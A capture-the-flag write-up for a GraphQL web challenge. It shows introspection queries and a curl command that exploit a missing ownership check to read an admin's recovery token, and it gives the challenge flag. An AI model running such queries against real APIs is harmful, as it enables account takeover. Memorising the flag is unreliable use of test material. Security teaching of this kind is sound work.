# PulseFit: Writeup (Web, Medium)

**Flag:** `flag{gr4phql_1ntr0sp3ct10n_3xp0s3s_t00_much}`
**Bug class:** GraphQL abuse — introspection + broken object-level authorization (IDOR)
**Skills:** reading a GraphQL schema via introspection, crafting queries, spotting a missing authz check

## Recon

The dashboard is a thin client over a GraphQL API. Open the browser network tab
(or read the page source) and you'll see:
- the endpoint `POST /graphql`,
- a demo bearer token embedded in the page JS,
- the UI only ever sends `{ me { username } workouts { title minutes } }`.

`GET /graphql` also serves a GraphiQL explorer.

## Step 1 — introspect the schema

Introspection is left enabled (a common production misconfiguration), so the
whole schema is readable even though the UI uses a slice of it:

```graphql
{
  __schema { queryType { fields { name } } }   # me, user, workouts
  __type(name: "User") { fields { name } }      # id, username, email, role, recoveryToken
}
```

Two things stand out that the dashboard never touches: a **`user(id)`** query and
a **`recoveryToken`** field on `User`.

## Step 2 — abuse user(id) (no ownership check)

You're authenticated as member `sam_k` (id 7). The `user(id)` resolver checks
only that you're logged in, not that the id is yours — broken object-level
authorization. So you can read any account, including the admin coach (id 1),
and ask for the sensitive field:

```graphql
{ user(id: "1") { username role recoveryToken } }
```

Send it with the demo token:

```bash
TOK=pf_demo_6f3a9c21b74e   # from the dashboard JS
curl -s http://HOST:PORT/graphql \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"query":"{ user(id:\"1\"){ username role recoveryToken } }"}'
```

`coach_amina`'s `recoveryToken` is the flag. (Sweeping ids 1..N finds the admin
without guessing — see `solve.py`.)
